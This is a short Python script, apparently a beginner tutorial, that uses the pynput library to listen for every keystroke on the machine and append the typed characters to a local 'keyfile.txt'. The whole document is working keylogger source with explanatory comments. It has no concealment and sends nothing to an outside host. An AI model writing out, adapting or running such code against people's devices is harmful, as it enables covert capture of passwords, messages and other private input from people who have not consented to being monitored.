from pynput import keyboard

#This function adds the input from the user to "keyfile.txt" file, appending it if that file already exists.
def keyPressed(key):
    print(str(key))
    #We are going to convert the key into a character, its not flawless so our except will try to handle that error so program doesn't crash.
    with open("keyfile.txt", 'a') as logKey:
        try:
            char = key.char
            logKey.write(char)
        except:
            print("Error getting char")


#the main method that activates when program is launched.
if __name__ == "__main__":
    #every time a key is pressed the listener sends that input to the keyPressed function.
    listener = keyboard.Listener(on_press=keyPressed)
    listener.start()
    input()

